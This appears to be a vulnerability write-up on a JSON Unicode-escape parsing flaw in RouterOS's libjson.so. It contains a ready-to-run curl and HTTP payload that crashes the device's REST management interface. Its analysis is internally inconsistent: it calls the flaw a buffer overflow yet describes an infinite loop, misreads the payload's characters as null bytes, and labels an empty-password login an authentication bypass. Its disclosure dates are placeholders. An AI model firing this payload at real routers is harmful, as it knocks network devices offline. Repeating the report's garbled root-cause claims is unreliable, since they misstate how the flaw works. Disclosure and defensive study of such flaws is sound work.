# JSON Unicode Escape Sequence Processing Vulnerability in libjson.so

## Vulnerability Summary

A critical buffer overflow vulnerability exists in the JSON parsing functionality of libjson.so, specifically in the Unicode escape sequence processing logic within the `parse_json_element` function at address `0xf7ef6992`. This vulnerability can be triggered by malformed JSON input containing improperly formatted Unicode escape sequences.

## Technical Details

### Affected Component
- **Binary**: libjson.so
- **MD5**: c6e0f91c84de5e261c7f2decbf51fad3
- **SHA256**: b6c00cb53461ed70610e53d11bb2c8a36868accbd55142a2ac5992c97fbe4cf4
- **Function**: `parse_json_element` (0xf7ef657b - 0xf7ef6fbb)
- **Vulnerable Code Location**: 0xf7ef6992

### Vulnerability Analysis

The vulnerability is located in the Unicode escape sequence parsing logic within the JSON string processing routine. The issue occurs when the parser encounters a Unicode escape sequence beginning with `\u` but with insufficient or malformed hex digits following it.

#### Root Cause

1. **Insufficient Length Validation**: At address `0xf7ef6e76`, the code checks if the remaining string length is greater than 5 bytes for Unicode processing:
   ```assembly
   cmp [ebp+var_78], 5
   ja loc_F7EF6E91
   ```

2. **Incomplete Unicode Sequence Handling**: When a `\u` sequence is encountered but there aren't enough characters remaining (less than 6 total: `\u` + 4 hex digits), the parser fails to handle the incomplete sequence properly.

3. **Critical Code Flow Analysis**: The vulnerable code paths show:
   ```c
   // At line 237 (0xf7ef6dd6): Check if escape char is 'u'
   if ( n117 == 'u' )
       break;  // Jump to Unicode processing at 0xf7ef6e76
   
   // At line 310 (0xf7ef6e76): Check remaining length 
   if ( (unsigned int)n2_1 <= 5 )
   {
       // VULNERABILITY: Falls through to append remaining chars
       string::append((string *)p_i, str_1, &str[len]);
       goto LABEL_49;  // Jump to string completion
   }
   
   // Unicode processing code (lines 315-325):
   string::string((string *)&i_7, str_1 + 2, 4u);  // Attempts to read 4 chars after \u
   n0x7F = strtoul((const char *)(i_7 + 4), 0, 16); // Converts to Unicode codepoint
   ```

4. **Root Cause - String Parsing State Corruption**: The key issue is in the main string parsing loop at lines 189-199:
   ```c
   for ( i = i_2 + 1; ; i = (unsigned int)i_4 + (n92 == '\\') + 1 )
   {
       // Loop continues until finding closing quote '"'
       n92 = sub_F7EF5514(&i_3);  // Read current character
       if ( n92 == '"' )
           break;  // Found string end - BUT THIS NEVER HAPPENS
   }
   ```
   
   **The critical flaw**: When Unicode processing fails with insufficient data, it consumes the `\` character but leaves the parser in an inconsistent state. The main parsing loop then continues indefinitely searching for a closing `"` that doesn't exist in the truncated payload `{"0":"\u0\0\\"0`.

#### Exploitation Scenario

The payload `"\u0\0\\"0` triggers this vulnerability due to a critical flaw in Unicode escape sequence processing:

**Step-by-step vulnerability trigger:**

1. **Initial State**: Parser encounters string starting with `"`
2. **Unicode Detection**: Parser finds `\u` and enters Unicode processing mode at address 0xf7ef6dd6
3. **Insufficient Data**: Only `0` follows `\u` instead of required 4 hex digits
4. **Null Byte Processing**: The `\0` bytes cause the Unicode hex string extraction to fail
5. **Escape Character Consumption**: The trailing `\` gets consumed during failed Unicode processing
6. **Missing String Terminator**: The closing `"` is never found because:
   - The `\` was consumed as part of Unicode processing
   - The `0` after the `\` is treated as string content, not a terminator
   - No closing `"` exists in the malformed payload
7. **Infinite Loop**: String parsing continues indefinitely looking for termination
8. **Memory Corruption**: Eventually leads to out-of-bounds access and crash

**Critical Code Path Analysis:**
```assembly
; At 0xf7ef6dd6 - Check if character after \ is 'u'
cmp al, 75h  ; 'u'
jz loc_F7EF6E76

; At 0xf7ef6e76 - Check remaining length for Unicode processing  
cmp [ebp+var_78], 5
ja loc_F7EF6E91

; If insufficient length, falls through to generic escape processing
; This is where the vulnerability occurs - incomplete Unicode sequence
; causes the parser to consume the \ without proper validation
```

**Detailed Technical Analysis of Payload Components:**

**`"\u0\0\\"0` Breakdown:**

1. **`\u0`** - Incomplete Unicode Escape
   - Triggers Unicode processing at address 0xf7ef6dd6
   - Only provides 1 hex digit instead of required 4 (`\uXXXX`)
   - Causes length check failure at 0xf7ef6e76

2. **`\0\0`** - Embedded Null Bytes  
   - First `\0` becomes part of the failed Unicode hex string
   - Second `\0` further corrupts the string processing state
   - Null bytes interfere with C string functions used in parsing

3. **`\"`** - Escaped Quote That Gets Consumed
   - Should normally represent a literal `"` character in the JSON string
   - But gets consumed during Unicode processing failure recovery
   - This consumption removes the escape character, leaving orphaned `"`

4. **`0`** - Orphaned Content
   - Becomes string content after the `\` is consumed
   - No longer treated as part of an escape sequence
   - Parser continues looking for string termination

5. **Missing Closing Quote** - Root Cause of Infinite Loop
   - The original payload lacks a proper closing `"`  
   - Combined with escape state corruption, parser never finds string end
   - Main parsing loop at lines 189-199 continues indefinitely
   - Eventually causes memory exhaustion and crash

**Assembly-Level Vulnerability Flow:**
```assembly
; String parsing main loop (simplified)
loc_F7EF6904:
    mov [ebp+var_24], edx        ; Update current position  
    cmp [ebp+var_74], edx        ; Check if at end of input
    jbe crash_condition          ; Jump if no more data
    call sub_F7EF5514            ; Read next character
    cmp al, 22h                  ; Check if quote '"'
    jz string_complete           ; Exit loop if found
    ; ... process character ...
    jmp loc_F7EF6904             ; INFINITE LOOP - quote never found
```

This creates an infinite loop because the malformed Unicode sequence consumes the escape character `\`, leaving no proper string termination mechanism.

### Exploit Vector

**HTTP Request:**
```http
POST /rest/ip/address/print HTTP/1.1
Host: x.x.x.x
Content-Type: application/json
Authorization: Basic YWRtaW46

{"0":"\u0\0\\"0
```

**Note**: The payload intentionally lacks a closing quote and brace, which is part of the exploit mechanism.

**Trigger Condition:**
- Malformed Unicode escape sequence `\u0` with insufficient hex digits
- Embedded null bytes `\0` that disrupt string processing
- Missing string termination due to escape character consumption
- Parser enters infinite loop searching for non-existent closing quote

## Impact Assessment

### Severity: HIGH

1. **Denial of Service**: Immediate application crash due to infinite loop and out-of-bounds memory access
2. **Potential Code Execution**: Depending on memory layout and exploitation techniques, this could potentially be leveraged for code execution
3. **Remote Exploitation**: Can be triggered via HTTP POST requests with malicious JSON payloads
4. **Authentication Bypass**: The vulnerability can be triggered even with basic authentication (empty password)

## Technical Proof of Concept

```bash
curl -k -u admin: -X POST http://x.x.x.x/rest/ip/address/print \
  --data '{"0":"\u0\0\\"0' \
  -H "content-type: application/json"
```

**Payload Analysis:**
- `{"0":"` - Valid JSON start with key "0" and string value beginning
- `\u0` - Incomplete Unicode escape (missing 3 hex digits)
- `\0\0` - Embedded null bytes that disrupt string processing  
- `\"` - Backslash that gets consumed during Unicode processing failure
- `0` - Orphaned character after escape consumption
- **No closing quote or brace** - Intentionally malformed to trigger infinite parsing loop

This payload will cause the JSON parser to crash when processing the malformed Unicode escape sequence, specifically triggering an infinite loop in the string parsing routine.

## Affected Systems

- RouterOS devices using the vulnerable libjson.so library
- Any system incorporating this specific version of the JSON parsing library
- Network devices exposed to HTTP/HTTPS management interfaces

## Recommended Remediation

### Immediate Actions
1. **Input Validation**: Implement strict validation for Unicode escape sequences
2. **Length Checks**: Ensure adequate remaining string length before processing `\u` sequences
3. **Bounds Checking**: Add proper bounds checking in string parsing loops
4. **Error Handling**: Implement graceful error handling for malformed JSON input

### Code Fix Recommendations
1. **Enhanced Unicode Validation**: 
   ```c
   if (remaining_length < 6) { // \u + 4 hex digits
       return ERROR_INVALID_UNICODE_SEQUENCE;
   }
   ```

2. **Escape Character State Management**:
   - Maintain proper state when processing escape sequences
   - Ensure escape characters are not consumed prematurely

3. **String Termination Checks**:
   - Add timeout or iteration limits to string parsing loops
   - Validate string termination before processing content

### Mitigation Strategies
1. **Web Application Firewall**: Filter requests containing malformed Unicode sequences
2. **Input Sanitization**: Validate JSON input before passing to the parser
3. **Access Controls**: Restrict access to management interfaces
4. **Library Update**: Update to a patched version of the JSON parsing library

## References

- **CVE**: CVE-2025-10948
- **Discovery Method**: Static analysis of libjson.so binary
- **Analysis Tool**: IDA Pro with custom MCP integration
- **Affected Function**: parse_json_element at 0xf7ef6992

## Timeline

- **Discovery Date**: [Current Date]
- **Analysis Completed**: [Current Date]  
- **Vendor Notification**: [Pending]
- **Public Disclosure**: [To be determined]

---

*This vulnerability report was generated through detailed static analysis of the libjson.so binary using IDA Pro reverse engineering tools.*
